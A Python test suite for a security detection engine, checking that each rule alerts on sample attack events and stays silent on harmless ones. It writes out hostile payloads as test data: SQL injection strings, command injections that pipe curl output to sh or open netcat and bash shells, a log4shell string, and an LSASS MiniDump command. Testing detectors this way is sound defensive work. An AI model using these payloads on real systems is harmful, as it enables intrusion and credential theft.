"""Every detection rule: one case that must raise an alert and cases that must stay silent."""

from datetime import UTC, datetime, timedelta
from itertools import permutations

import pytest
from pydantic import ValidationError

from app.contracts import Detection, Event, EventLabel, LabelStatus, Provenance, Severity
from app.detection.engine import Detector, detections_by_event
from app.detection.rules import RULES_PATH, active_rules, load_rules

T0 = datetime(2026, 12, 28, 9, 0, tzinfo=UTC)
RULES = active_rules()
BY_ID = {r.id: r for r in RULES.rules}
LINUX, WEB, WINDOWS = "linux-auth", "web-access", "windows-events"
FIREWALL, IDS = "fortigate", "suricata"


def ev(number, event_type, *, at=0.0, source=LINUX, host="web-01", ip=None, user=None, **extra):
    """at: minutes after T0."""
    return Event(
        event_id=f"e{number:03}",
        timestamp=T0 + timedelta(minutes=at),
        ingested_at=T0 + timedelta(days=1),
        event_type=event_type,
        host=host,
        src_ip=ip,
        user=user,
        label=EventLabel(status=LabelStatus.UNLABELLED),
        summary="A test event",
        provenance=Provenance(
            dataset_id=source, source_file="x.log", record_ref=f"x.log:{number}", source_format="t"
        ),
        extra_fields=extra,
    )


def findings(events, source=LINUX):
    detector = Detector(RULES, source)
    for event in events:
        detector.add(event)
    return detector.findings()


def fired(events, source=LINUX):
    return {f.detection.rule_id for f in findings(events, source)}


def failures(count, *, gap=1.0, start=0, ip="203.0.113.50", users=("root",), host="web-01"):
    return [
        ev(start + n, "logon_failure", at=(start + n) * gap, ip=ip, host=host,
           user=users[n % len(users)])
        for n in range(count)
    ]  # fmt: skip


def sudo(command, **extra):
    return [ev(1, "privileged_command", user="deploy", command=command, **extra)]


def web(url, status=200, number=1, at=0.0):
    return ev(number, "http_request", at=at, source=WEB, ip="203.0.113.50", status=status,
              url_decoded=url, path=url.split("?")[0])  # fmt: skip


def win(event_type, **extra):
    return [ev(1, event_type, source=WINDOWS, **extra)]


def tickets(services, *, encryption="0x17", status="0x0", user="dave", gap=1.0, event_id=4769):
    """Kerberos service tickets (4769) asked for by one account from one address."""
    return [
        ev(n, "credential_validation", at=n * gap, source=WINDOWS, ip="10.10.4.66", user=user,
           EventID=event_id, ServiceName=name, TicketEncryptionType=encryption, Status=status)
        for n, name in enumerate(services)
    ]  # fmt: skip


SERVICES = ("svc_sql", "svc_backup", "svc_web")


def probes(count, *, ports=True, gap=0.25, blocked=True, source=FIREWALL, ip="203.0.113.50"):
    """Connections from one address: to `count` ports of one host, or one port of `count` hosts."""
    kind = "network_connection_blocked" if blocked else "network_connection"
    return [
        ev(n, kind, at=n * gap, source=source, ip=ip).model_copy(
            update={"dst_port": 1000 + n if ports else 3389,
                    "dst_ip": "10.10.1.21" if ports else f"10.10.1.{30 + n}"}
        )
        for n in range(count)
    ]  # fmt: skip


FIVE = ("root", "admin", "test", "oracle", "git")
# rule -> (source, events that must raise it, events that must not)
CASES = {
    "auth-brute-force": (
        LINUX,
        failures(5),
        [
            failures(4),
            failures(5, gap=3),  # 12 minutes from the first to the last
            failures(3) + failures(2, start=3, ip="203.0.113.51"),  # two addresses
            failures(3) + failures(2, start=3, host="web-02"),
            failures(5, ip=None),  # nothing to hold the group together
            [ev(n, "logon_success", at=n, ip="203.0.113.50") for n in range(5)],
        ],
    ),
    "auth-password-spraying": (
        LINUX,
        failures(5, users=FIVE),
        [failures(9, users=FIVE[:4]), failures(5, users=FIVE, gap=3)],
    ),
    "auth-success-after-failures": (
        LINUX,
        [*failures(5), ev(9, "logon_success", at=30, ip="203.0.113.50", user="root")],
        [
            [*failures(4), ev(9, "logon_success", at=5, ip="203.0.113.50")],
            [*failures(5), ev(9, "logon_success", at=5, ip="203.0.113.51")],
            [*failures(5), ev(9, "logon_success", at=31, ip="203.0.113.50")],  # only 4 in 30 min
            [ev(9, "logon_success", at=-1, ip="203.0.113.50"), *failures(5)],  # success first
        ],
    ),
    "linux-sudo-sensitive": (
        LINUX,
        sudo("/usr/bin/cat /etc/shadow"),
        [
            sudo("/usr/bin/systemctl restart nginx"),
            sudo("/usr/bin/chmod 0644 /etc/motd"),
            sudo("/usr/bin/curl -o /tmp/a https://example.org/a"),
            sudo("/usr/bin/nc -z db-01 5432"),
        ],
    ),
    "linux-sudo-denied": (
        LINUX,
        sudo("/bin/ls", action="failed"),
        [sudo("/bin/ls", action="success")],
    ),
    "account-created": (
        LINUX,
        [ev(1, "account_created", user="backup2")],
        [[ev(1, "account_change", user="backup2")]],
    ),
    "privileged-group-change": (
        LINUX,
        [ev(1, "account_change", user="backup2", group="sudo")],
        [
            [ev(1, "account_change", user="backup2", group="printers")],
            [ev(1, "account_change", user="backup2")],  # a password change
        ],
    ),
    "web-scan": (
        WEB,
        [web(f"/{n}", 404, n, n / 10) for n in range(15)],
        [
            [web(f"/{n}", 404, n, n / 10) for n in range(14)],
            [web("/same", 404, n, n / 10) for n in range(40)],  # one dead link
            [web(f"/{n}", 200, n, n / 10) for n in range(40)],  # a fast reader
            [web(f"/{n}", 404, n, n) for n in range(40)],  # one a minute
        ],
    ),
    "web-sql-injection": (
        WEB,
        [web("/p?id=1' UNION ALL SELECT password FROM users")],
        [
            [web("/search?q=select a union representative")],
            [web("/search?q=it's a trap")],
            [web("/p?sort=price;asc")],
        ],
    ),
    "web-path-traversal": (
        WEB,
        [web("/img?f=../../../../etc/hosts", 403)],
        [[web("/a/../b")], [web("/docs/etc/password-policy")]],
    ),
    "web-command-injection": (
        WEB,
        [web("/ping?h=1.1.1.1;cat /tmp/x", 500)],
        [[web("/shop?q=cat; food")], [web("/a|b")], [web("/run?cmd=status")]],
    ),
    "web-secret-file-read": (
        WEB,
        [web("/.env")],
        [[web("/.env", 404)], [web("/.env", 301)], [web("/docs/environment")]],
    ),
    "windows-lsass-dump": (
        WINDOWS,
        win("process_creation",
            CommandLine=r"rundll32.exe C:\Windows\comsvcs.dll, MiniDump 624 C:\x.dmp full"),
        [
            win("process_creation", CommandLine="procdump.exe -ma notepad.exe"),
            win("process_creation", CommandLine="rundll32.exe shell32.dll,Control_RunDLL"),
        ],
    ),
    "windows-lsass-access": (
        WINDOWS,
        win("process_access", TargetImage=r"C:\Windows\system32\lsass.exe",
            GrantedAccess="0x1010"),
        [
            win("process_access", TargetImage=r"C:\Windows\system32\lsass.exe",
                GrantedAccess="0x1000"),
            win("process_access", TargetImage=r"C:\Windows\explorer.exe", GrantedAccess="0x1010"),
        ],
    ),
    "windows-log-cleared": (
        WINDOWS,
        win("audit_log_cleared"),
        [win("process_creation", CommandLine="notepad.exe")],
    ),
    "windows-encoded-powershell": (
        WINDOWS,
        win("process_creation", CommandLine="powershell.exe -nop -enc " + "SQBFAFgA" * 5),
        [
            win("process_creation", CommandLine="powershell.exe -ExecutionPolicy Bypass -File a"),
            win("process_creation", CommandLine="powershell.exe -Encoding utf8"),
        ],
    ),
    "windows-kerberoasting": (
        WINDOWS,
        tickets(SERVICES),
        [tickets(SERVICES[:2]), tickets(SERVICES, encryption="0x12"),
         tickets(SERVICES, status="0x1b"), tickets(SERVICES, gap=6),
         tickets(("krbtgt", "WEB-01$", "MAIL-01$")), tickets(SERVICES, event_id=4768),
         tickets(("svc_sql", "svc_sql", "svc_sql"))],
    ),
    "net-port-scan": (
        FIREWALL,
        probes(10),
        [probes(9), probes(10, blocked=False), probes(10, gap=0.6), probes(10, ports=False)],
    ),
    "net-host-sweep": (
        IDS,
        probes(10, ports=False, source=IDS),
        [probes(9, ports=False, source=IDS), probes(10, ports=False, blocked=False, source=IDS),
         probes(10, source=IDS)],
    ),
    "windows-suspicious-service": (
        WINDOWS,
        win("service_installation", ImagePath=r"%COMSPEC% /c echo x > \\.\pipe\x"),
        [win("service_installation", ImagePath=r"C:\Program Files\Backup\agent.exe")],
    ),
}  # fmt: skip


def test_every_rule_has_a_case():
    assert set(CASES) == set(BY_ID)


@pytest.mark.parametrize("rule_id", CASES)
def test_the_rule_fires(rule_id):
    source, attack, _ = CASES[rule_id]
    found = [f for f in findings(attack, source) if f.detection.rule_id == rule_id]
    assert len(found) == 1, "one attack, one alert"
    rule = BY_ID[rule_id]
    assert found[0].detection == RULES.detection(rule)
    assert dict(found[0].group).keys() == set(rule.group_by)


@pytest.mark.parametrize(
    ("rule_id", "events"), [(r, quiet) for r, (_, _, all_) in CASES.items() for quiet in all_]
)
def test_the_rule_stays_silent(rule_id, events):
    assert rule_id not in fired(events, CASES[rule_id][0])


# ---- the engine --------------------------------------------------------------------------------


def test_the_window_edge_is_inside():
    assert fired(failures(5, gap=2.5)) == {"auth-brute-force"}  # exactly 10 minutes
    assert fired(failures(5, gap=2.51)) == set()


def test_the_order_of_the_lines_changes_nothing():
    events = [*failures(5), ev(9, "logon_success", at=9, ip="203.0.113.50", user="root")]
    expected = findings(events)
    assert all(findings(order) == expected for order in list(permutations(events))[::37])


def test_a_long_attack_is_one_alert_and_a_later_one_is_another():
    hour = failures(120, gap=0.5)
    later = failures(5, start=1000)
    found = findings([*hour, *later])
    assert [len(f.hits) for f in found] == [120, 5]
    assert len({f.alert_id("upl-1") for f in found}) == 2
    assert found[0].alert_id("upl-1") == findings(hour)[0].alert_id("upl-1")
    assert found[0].alert_id("upl-1") != found[0].alert_id("upl-2")


def test_only_the_matching_events_become_suspicious():
    events = [*failures(5, gap=5), ev(9, "logon_success", at=21, ip="203.0.113.50", user="root")]
    found = findings(events)
    assert [f.detection.rule_id for f in found] == ["auth-success-after-failures"]
    assert [h.event_id for h in found[0].before] == [f"e{n:03}" for n in range(5)]
    assert set(detections_by_event(found)) == {"e009"}


def test_normal_failures_far_from_the_attack_are_not_part_of_it():
    found = findings([*failures(5), *failures(1, start=300)])
    assert [len(f.hits) for f in found] == [5]


def test_a_dataset_label_is_never_read():
    label = EventLabel(status=LabelStatus.FLAGGED, attack_type="DoS", raw_value="DoS")
    events = [e.model_copy(update={"label": label}) for e in failures(4)]
    assert fired(events) == set()


@pytest.mark.parametrize("source", ["unsw-nb15", "nf-unsw-nb15-v3", "precinct6", "fixture"])
def test_labelled_evaluation_data_is_not_judged(source):
    assert RULES.for_source(source) == []


def test_repeated_findings_of_a_source_tool_are_one_alert():
    detection = Detection(
        rule_id="wazuh:5712", rule_version="source", source="source_tool", title="Brute force",
        severity=Severity.MEDIUM, confidence=0.7, attack_type=None, technique_id=None,
    )  # fmt: skip
    events = [
        ev(n, "security_finding", at=at, ip="203.0.113.50").model_copy(
            update={"detections": [detection]}
        )
        for n, at in enumerate((0, 10, 20, 60))
    ]
    found = findings(events, "wazuh-alerts")
    assert [len(f.hits) for f in found] == [3, 1]
    assert detections_by_event(found) == {}, "the finding is on the event already"


# ---- the rule file -----------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("old", "new"),
    [
        ('technique = "T1110"', 'technique = "T9999"'),
        ('id = "auth-password-spraying"', 'id = "auth-brute-force"'),
        ('group_by = ["host", "src_ip"]', 'group_by = ["hots"]'),
        ("confidence = 0.8", "confidence = 1.8"),
        ('op = "is"', 'op = "like"'),
        ('distinct = "user"', 'distnct = "user"'),
    ],
)
def test_a_broken_rule_file_is_refused(tmp_path, old, new):
    text = RULES_PATH.read_text(encoding="utf-8")
    assert old in text
    path = tmp_path / "rules.toml"
    path.write_text(text.replace(old, new, 1), encoding="utf-8")
    with pytest.raises(ValidationError):
        load_rules(path)


def test_the_hash_names_the_exact_rules(tmp_path):
    path = tmp_path / "rules.toml"
    path.write_bytes(RULES_PATH.read_bytes().replace(b"\n", b"\r\n"))
    assert load_rules(path).sha256 == RULES.sha256  # a Windows checkout is the same file
    path.write_bytes(RULES_PATH.read_bytes() + b"# changed\n")
    assert load_rules(path).sha256 != RULES.sha256


# ---- web patterns: what must fire and what must not --------------------------------------------

ATTACKS = {
    "web-sql-injection": [
        "/p?id=1 union select 1,2",
        "/p?id=1 union all select null",
        "/p?id=1 UNION DISTINCT SELECT 1",
        "/p?id=1/**/union/**/select/**/1",
        "/p?id=-1 union(select 1)",
        "/p?id=1 union\nselect 1",
        "/p?id=1 union/*!50000 select*/ 1",
        "/p?id=1 union--x\nselect 1",
        "/p?id=1' or '1'='1",
        "/p?id=1' and 1=1",
        "/p?id=1 and sleep(5)",
        "/p?id=benchmark(1000000,md5(1))",
        "/p?id=1;select pg_sleep(5)",
        "/p?t=information_schema.tables",
        "/p?t=information_schema . `columns`",
        "/p?id=1;drop table users",
        "/p?id=1; DELETE FROM users",
        "/p?id=1;insert into users values(1)",
        "/p?id=1;update users set admin=1",
        "/p?id=1;drop/**/table users",
    ],
    "web-path-traversal": [
        "/img?f=../../../../etc/hosts",
        "/f?p=/etc/passwd",
        "/f?p=/etc/shadow&x=1",
        "/f?p=..\\..\\windows\\win.ini",
    ],
    "web-command-injection": [
        "/ping?h=1.1.1.1;id",
        "/ping?h=1.1.1.1|id",
        "/ping?h=1.1.1.1 | whoami",
        "/x?a=`id`",
        "/x?a=$(id)",
        "/x?a=1&&uname -a",
        "/x?a=;cat /etc/hosts",
        "/x?a=|cat${IFS}/tmp/a",
        "/x?a=;cat</tmp/a",
        "/x?a=;wget http://203.0.113.9/x",
        "/x?a=1|curl -s 203.0.113.9|sh",
        "/x?a=;nc 203.0.113.9 4444",
        "/x?a=;ping -c 5 203.0.113.9",
        "/x?a=;bash -i",
        "/x?a=;id;",
        "/x?a=${jndi:ldap://203.0.113.9/a}",
        "/shell.php?cmd=id",
        "/shell.php?cmd=cat /etc/hosts",
    ],
}
HARMLESS = [
    "/blog/how-to-union-of-two-select-lists",
    "/news/student-union-to-select-new-president",
    "/search?q=select a union representative",
    "/wiki/Benchmark (computing)",
    "/docs/postgres/information_schema.html",
    "/docs/information_schema",
    "/status;update page",
    "/shop;id=5",
    "/list?sort=name|id-asc",
    "/list?tags=dog|cat",
    "/list?tags=dog|cat|bird",
    "/jobs?skills=ping|curl|wget",
    "/shop?q=cat; food",
    "/a|b",
    "/run?cmd=status",
    "/run?cmd=id-card",
    "/blog/etc/passwd-explained",
    "/docs/etc/password-policy",
    "/p?sort=price;asc",
    "/a/../b",
    "/search?q=it's a trap",
    "/basket;insert-coin",
    "/files/win.ini-guide.html",
]


@pytest.mark.parametrize(("rule", "url"), [(r, u) for r, urls in ATTACKS.items() for u in urls])
def test_known_web_attacks_fire(rule, url):
    assert rule in fired([web(url)], WEB)


@pytest.mark.parametrize("url", HARMLESS)
def test_harmless_addresses_stay_silent(url):
    assert fired([web(url)], WEB) == set()


@pytest.mark.parametrize(
    "unit",
    ["union ", "union/*!", "union/*!*/", "/**/", "' ", "'or ", ";", "; ", "|", "../", "cat ", "a",
     "union(", "--\n", ";update x ", "information_schema ", "sleep ", "`", "$("],
)  # fmt: skip
def test_hostile_text_cannot_slow_the_rules_down(unit):
    import time

    url = "/p?x=union" + unit * (64_000 // len(unit))
    started = time.perf_counter()
    fired([web(url)], WEB)
    assert time.perf_counter() - started < 2
